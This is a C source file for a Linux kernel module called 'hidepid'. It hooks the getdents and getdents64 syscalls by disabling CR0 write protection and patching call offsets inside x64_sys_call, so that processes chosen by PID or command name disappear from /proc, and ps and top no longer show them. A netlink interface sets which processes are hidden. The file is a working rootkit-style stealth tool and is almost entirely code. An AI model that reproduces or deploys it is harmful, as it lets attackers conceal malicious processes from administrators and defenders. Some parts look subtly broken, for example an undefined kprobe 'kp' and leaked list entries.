#define pr_fmt(fmt) "hidepid: " fmt

#include <linux/sched.h>
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/proc_ns.h>
#include <linux/fdtable.h>
#include <net/genetlink.h>

#include "hidepid.h"

enum { HIDE_UNKNOWN, HIDE_BY_PID, HIDE_BY_COMM };

struct hide_pid {
	int type;
	union {
		pid_t pid;
		char comm[TASK_COMM_LEN];
	};
	struct list_head list;
};

static LIST_HEAD(hide_pid_list);

// hook syscall table from https://github.com/1337-42/FlipSwitch-dev/
// apparently because the linux kernel v6.9 did some breaking changes
unsigned long cr0;
static unsigned long* __sys_call_table;

void* sys_call;
typedef asmlinkage long (*t_syscall)(const struct pt_regs*);
static t_syscall orig_getdents;
static t_syscall orig_getdents64;
static t_syscall orig_kill;

typedef unsigned long (*kallsyms_lookup_name_t)(const char* name);
kallsyms_lookup_name_t kallsyms_lookup_name_ = NULL;

static unsigned long resolve_sym(char* symbol) {
	if (kallsyms_lookup_name_ == NULL) {
		register_kprobe(&kp);
		kallsyms_lookup_name_ = (kallsyms_lookup_name_t)kp.addr;
		unregister_kprobe(&kp);
	}
	return kallsyms_lookup_name_(symbol);
}

static unsigned long* get_syscall_table_bf(void) {
	unsigned long* syscall_table;

	syscall_table = (unsigned long*)resolve_sym("sys_call_table");
	return syscall_table;
}

static struct task_struct* find_task(pid_t pid) {
	struct task_struct* p = current;
	for_each_process(p) {
		if (p->pid == pid)
			return p;
	}
	return NULL;
}

static int add_hide_pid(pid_t pid) {
	struct hide_pid* hide_pid_item;
	hide_pid_item = kzalloc(sizeof(*hide_pid_item), GFP_KERNEL);
	if (!hide_pid_item)
		return -ENOMEM;
	hide_pid_item->type = HIDE_BY_PID;
	hide_pid_item->pid = pid;
	list_add_tail(&hide_pid_item->list, &hide_pid_list);
	return 0;
}

static int add_hide_pid_comm(char* comm) {
	struct hide_pid* hide_pid_item;
	hide_pid_item = kzalloc(sizeof(*hide_pid_item), GFP_KERNEL);
	if (!hide_pid_item)
		return -ENOMEM;
	hide_pid_item->type = HIDE_BY_COMM;
	strncpy(hide_pid_item->comm, comm, TASK_COMM_LEN - 1);
	list_add_tail(&hide_pid_item->list, &hide_pid_list);
	return 0;
}

static int remove_hide_pid(pid_t pid) {
	struct hide_pid* hide_pid_item;
	struct hide_pid* tmp;
	list_for_each_entry_safe(hide_pid_item, tmp, &hide_pid_list, list) {
		if (hide_pid_item->type == HIDE_BY_PID && hide_pid_item->pid == pid) {
			list_del(&hide_pid_item->list);
			return 0;
		}
	}
	return 1;
}

static int remove_hide_pid_comm(char* comm) {
	struct hide_pid* hide_pid_item;
	struct hide_pid* tmp;
	list_for_each_entry_safe(hide_pid_item, tmp, &hide_pid_list, list) {
		if (hide_pid_item->type == HIDE_BY_COMM && strcmp(hide_pid_item->comm, comm) == 0) {
			list_del(&hide_pid_item->list);
			return 0;
		}
	}
	return 1;
}

static int is_invisible(pid_t pid) {
	struct task_struct* task;
	struct hide_pid* hide_pid_item;
	if (!pid)
		return 0;
	list_for_each_entry(hide_pid_item, &hide_pid_list, list) {
		if (hide_pid_item->type == HIDE_BY_PID) {
			if (pid == hide_pid_item->pid)
				return 1;
		}
	}
	task = find_task(pid);
	if (!task)
		return 0;
	list_for_each_entry(hide_pid_item, &hide_pid_list, list) {
		if (hide_pid_item->type == HIDE_BY_COMM) {
			if (strcmp(task->comm, hide_pid_item->comm) == 0)
				return 1;
		}
	}
	return 0;
}

static asmlinkage long hooked_getdents64(const struct pt_regs* pt_regs) {
	int fd = (int)pt_regs->di;
	struct linux_dirent* dirent = (struct linux_dirent*)pt_regs->si;
	int ret = orig_getdents64(pt_regs), err;
	unsigned short is_proc = 0;
	unsigned long off = 0;
	struct linux_dirent64 *dir, *kdirent, *prev = NULL;
	struct inode* d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;
	if (d_inode->i_ino == PROCFS_ROOT_INO && !MAJOR(d_inode->i_rdev))
		is_proc = 1;

	while (off < ret) {
		dir = (void*)kdirent + off;
		if ((is_proc && is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void*)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

static asmlinkage long hooked_getdents(const struct pt_regs* pt_regs) {
	int fd = (int)pt_regs->di;
	struct linux_dirent* dirent = (struct linux_dirent*)pt_regs->si;
	int ret = orig_getdents(pt_regs), err;
	unsigned short is_proc = 0;
	unsigned long off = 0;
	struct linux_dirent *dir, *kdirent, *prev = NULL;
	struct inode* d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;
	if (d_inode->i_ino == PROCFS_ROOT_INO && !MAJOR(d_inode->i_rdev))
		is_proc = 1;

	while (off < ret) {
		dir = (void*)kdirent + off;
		if ((is_proc && is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void*)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

static inline void write_cr0_forced(unsigned long val) {
	unsigned long __force_order;
	asm volatile("mov %0, %%cr0" : "+r"(val), "+m"(__force_order));
}

static inline void protect_memory(void) { write_cr0_forced(cr0); }

static inline void unprotect_memory(void) { write_cr0_forced(cr0 & ~0x00010000); }

static void flipswitch_func(void* target_func, void* hooked_func) {
	unsigned char* func_ptr = (unsigned char*)sys_call;

	for (size_t i = 0; i < DUMP_SIZE - 4; ++i) {
		if (func_ptr[i] == 0xe9 || func_ptr[i] == 0xe8) {
			int32_t rel = *(int32_t*)(func_ptr + i + 1);
			void* call_addr = (void*)((uintptr_t)sys_call + i + 5 + rel);

			if (call_addr == target_func) {
				int32_t new_rel = (uintptr_t)hooked_func - ((uintptr_t)sys_call + i + 5);
				int hooked_offset = i + 1;

				memcpy(func_ptr + hooked_offset, &new_rel, sizeof(new_rel));
				break;
			}
		}
	}
}

static const struct nla_policy hide_pid_by_pid_policy[ATTR_MAX + 1] = {
    [ATTR_VALUE_PID] = {.type = NLA_S32},
};

static const struct nla_policy hide_pid_by_comm_policy[ATTR_MAX + 1] = {
    [ATTR_STR_COMM] = {.type = NLA_STRING},
};

static struct genl_family hidepid_family;

static int send_reply(struct genl_info* info, int cmd, s32 value) {
	struct sk_buff* skb;
	void* msg_head;
	int ret;

	skb = genlmsg_new(NLMSG_GOODSIZE, GFP_KERNEL);
	if (!skb)
		return -ENOMEM;

	msg_head = genlmsg_put(skb, 0, info->snd_seq, &hidepid_family, 0, cmd);

	if (!msg_head) {
		nlmsg_free(skb);
		return -ENOMEM;
	}

	ret = nla_put_s32(skb, ATTR_REPLY, value);
	if (ret) {
		nlmsg_free(skb);
		return ret;
	}

	genlmsg_end(skb, msg_head);

	return genlmsg_unicast(&init_net, skb, info->snd_portid);
}

static int handle_add_hide_pid(struct sk_buff* skb, struct genl_info* info) {
	s32 pid;

	if (!info->attrs[ATTR_VALUE_PID])
		return -EINVAL;

	pid = nla_get_s32(info->attrs[ATTR_VALUE_PID]);

	pr_info("received add pid = %d\n", pid);

	int ret = add_hide_pid(pid);
	if (ret < 0)
		return ret;

	return send_reply(info, CMD_ADD_PID, 0);
}

static int handle_add_hide_pid_comm(struct sk_buff* skb, struct genl_info* info) {
	char comm[16];

	if (!info->attrs[ATTR_STR_COMM])
		return -EINVAL;

	nla_strscpy(comm, info->attrs[ATTR_STR_COMM], sizeof(comm));

	pr_info("received add comm = %s\n", comm);

	int ret = add_hide_pid_comm(comm);
	if (ret < 0)
		return ret;

	return send_reply(info, CMD_ADD_COMM, 0);
}

static int handle_remove_hide_pid(struct sk_buff* skb, struct genl_info* info) {
	s32 pid;

	if (!info->attrs[ATTR_VALUE_PID])
		return -EINVAL;

	pid = nla_get_s32(info->attrs[ATTR_VALUE_PID]);

	pr_info("received remove pid = %d\n", pid);

	int ret = remove_hide_pid(pid);
	if (ret < 0)
		return ret;

	return send_reply(info, CMD_REMOVE_PID, 0);
}

static int handle_remove_hide_pid_comm(struct sk_buff* skb, struct genl_info* info) {
	char comm[16];

	if (!info->attrs[ATTR_STR_COMM])
		return -EINVAL;

	nla_strscpy(comm, info->attrs[ATTR_STR_COMM], sizeof(comm));

	pr_info("received remove comm = %s\n", comm);

	int ret = remove_hide_pid_comm(comm);
	if (ret < 0)
		return ret;

	return send_reply(info, CMD_REMOVE_COMM, 0);
}

static const struct genl_ops hide_pid_ops[] = {
    {
        .cmd = CMD_ADD_PID,
        .flags = 0,
        .policy = hide_pid_by_pid_policy,
        .doit = handle_add_hide_pid,
    },
    {
        .cmd = CMD_ADD_COMM,
        .flags = 0,
        .policy = hide_pid_by_comm_policy,
        .doit = handle_add_hide_pid_comm,
    },
    {
        .cmd = CMD_REMOVE_PID,
        .flags = 0,
        .policy = hide_pid_by_pid_policy,
        .doit = handle_remove_hide_pid,
    },
    {
        .cmd = CMD_REMOVE_COMM,
        .flags = 0,
        .policy = hide_pid_by_comm_policy,
        .doit = handle_remove_hide_pid_comm,
    },
};

static struct genl_family hidepid_family = {
    .name = FAMILY_NAME,
    .version = FAMILY_VERSION,
    .maxattr = ATTR_MAX,
    .ops = hide_pid_ops,
    .n_ops = ARRAY_SIZE(hide_pid_ops),
    .module = THIS_MODULE,
};

static int __init hidepid_init(void) {
	__sys_call_table = get_syscall_table_bf();
	if (!__sys_call_table)
		return -1;

	cr0 = read_cr0();

	sys_call = (t_syscall)resolve_sym("x64_sys_call");
	if (!sys_call)
		return -1;

	orig_getdents = (t_syscall)__sys_call_table[__NR_getdents];
	orig_getdents64 = (t_syscall)__sys_call_table[__NR_getdents64];
	orig_kill = (t_syscall)__sys_call_table[__NR_kill];

	unprotect_memory();
	flipswitch_func(orig_getdents, hooked_getdents);
	flipswitch_func(orig_getdents64, hooked_getdents64);
	protect_memory();

	int ret = genl_register_family(&hidepid_family);

	if (ret)
		pr_err("failed to register\n");
	else
		pr_info("registered\n");

	return 0;
}

static void __exit hidepid_cleanup(void) {
	unprotect_memory();
	flipswitch_func(hooked_getdents, orig_getdents);
	flipswitch_func(hooked_getdents64, orig_getdents64);
	protect_memory();

	struct hide_pid* item;
	struct hide_pid* tmp;
	list_for_each_entry_safe(item, tmp, &hide_pid_list, list) {
		list_del(&item->list);
		kfree(item);
	}
	genl_unregister_family(&hidepid_family);
	pr_info("unregistered\n");
}

module_init(hidepid_init);
module_exit(hidepid_cleanup);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("quanmcvn");
MODULE_DESCRIPTION("Linux Kernel Module to hide process from ps/top like program based on pid/comm, receives via usermode using nettlink.");